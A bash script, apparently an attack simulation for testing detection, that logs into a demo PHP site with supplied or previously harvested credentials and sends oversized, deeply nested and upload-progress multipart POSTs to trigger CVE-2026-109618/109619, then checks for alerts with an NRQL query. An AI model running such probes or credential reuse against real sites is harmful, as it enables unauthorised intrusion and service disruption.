#!/bin/bash
# CVE-2026-109618/109619 誘発試行
# - 大量パラメータ POST（param_count_exceeded）
# - 深いネスト POST（nest_depth_exceeded）
# - upload_progress フィールド付き multipart POST（upload_progress_field）

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
if [ -f /tmp/found_creds.txt ] && [ -s /tmp/found_creds.txt ]; then
    CREDS=$(head -1 /tmp/found_creds.txt)
fi
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS"  | cut -d: -f2-)

log "=== CVE-2026-109618/109619 誘発試行 ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# POSTを受け付けるエンドポイントをクロールで探す
if [ ! -f "$DISCOVERED_FORMS" ]; then
    crawl_site
fi

# フォームのactionから POST エンドポイントを取得、なければよくあるパスを使う
POST_ENDPOINT=$(grep -m1 "" "$DISCOVERED_FORMS" 2>/dev/null || echo "")
if [ -z "$POST_ENDPOINT" ]; then
    POST_ENDPOINT="/bulletin/posts"
fi
log "対象エンドポイント: $POST_ENDPOINT"
CSRF=$(get_csrf "/dashboard")
sleep_delay

# -----------------------------------------------------------------------
# Step1: 大量パラメータ POST（閾値200超を狙って500件送る）
# -----------------------------------------------------------------------
log "Step1: 大量パラメータ POST（500件）..."
BODY="_token=${CSRF}&title=test&body=test&category_id=1"
for i in $(seq 1 500); do
    BODY="${BODY}&p${i}=v${i}"
done
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL${POST_ENDPOINT}" \
    --data-raw "$BODY")
ok "大量パラメータ POST: HTTP $STATUS"
sleep_delay

# -----------------------------------------------------------------------
# Step2: 深いネスト POST（ネスト深さ閾値8超を狙って12段）
# -----------------------------------------------------------------------
log "Step2: 深いネスト POST（12段ネスト）..."
CSRF=$(get_csrf "/dashboard")
# a[b][c][d][e][f][g][h][i][j][k][l]=x のようなネスト
NESTED_KEY="a%5Bb%5D%5Bc%5D%5Bd%5D%5Be%5D%5Bf%5D%5Bg%5D%5Bh%5D%5Bi%5D%5Bj%5D%5Bk%5D%5Bl%5D"
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL${POST_ENDPOINT}" \
    --data-urlencode "_token=${CSRF}" \
    --data-urlencode "title=test" \
    --data-urlencode "body=test" \
    --data-urlencode "category_id=1" \
    -d "${NESTED_KEY}=x")
ok "深いネスト POST: HTTP $STATUS"
sleep_delay

# -----------------------------------------------------------------------
# Step3: upload_progress フィールド付き multipart POST
#        （CVE-2026-109619: session.upload_progress 経由の残留状態）
# -----------------------------------------------------------------------
log "Step3: upload_progress フィールド付き multipart POST..."
CSRF=$(get_csrf "/dashboard")

# ファイルアップロードエンドポイントを探す
UPLOAD_ENDPOINT=$(grep -iE "(upload|file)" "$DISCOVERED_FORMS" 2>/dev/null | head -1 || echo "")
[ -z "$UPLOAD_ENDPOINT" ] && UPLOAD_ENDPOINT="/files/upload"
log "アップロードエンドポイント: $UPLOAD_ENDPOINT"

echo "test" > /tmp/test_shape.txt
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL${UPLOAD_ENDPOINT}" \
    -F "_token=${CSRF}" \
    -F "PHP_SESSION_UPLOAD_PROGRESS=detect_test" \
    -F "file=@/tmp/test_shape.txt;type=text/plain")
ok "upload_progress フィールド付き POST: HTTP $STATUS"
rm -f /tmp/test_shape.txt
sleep_delay

# -----------------------------------------------------------------------
# Step4: 大量パラメータ + upload_progress の複合（より強い誘発）
# -----------------------------------------------------------------------
log "Step4: 大量パラメータ + upload_progress 複合..."
CSRF=$(get_csrf "/dashboard")
echo "test" > /tmp/test_shape2.txt
EXTRA_FIELDS=()
for i in $(seq 1 300); do
    EXTRA_FIELDS+=(-F "p${i}=v${i}")
done
# eval で組み立てると file=@...;type=... のクオートが再パース時に失われ、
# ";" がコマンド区切りとして解釈されてしまう（-F: command not found）ため
# 配列展開で直接渡す。
curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL${UPLOAD_ENDPOINT}" \
    -F "_token=${CSRF}" \
    -F "PHP_SESSION_UPLOAD_PROGRESS=detect_test_combined" \
    -F "file=@/tmp/test_shape2.txt;type=text/plain" \
    "${EXTRA_FIELDS[@]}" | xargs -I{} bash -c 'ok "複合POST: HTTP {}"' 2>/dev/null || \
    ok "複合POST 完了"
rm -f /tmp/test_shape2.txt

log "CVE-2026-109618/109619 誘発試行完了"
log "NRQLで確認: FROM AbnormalPostShape SELECT * SINCE 30 minutes ago"
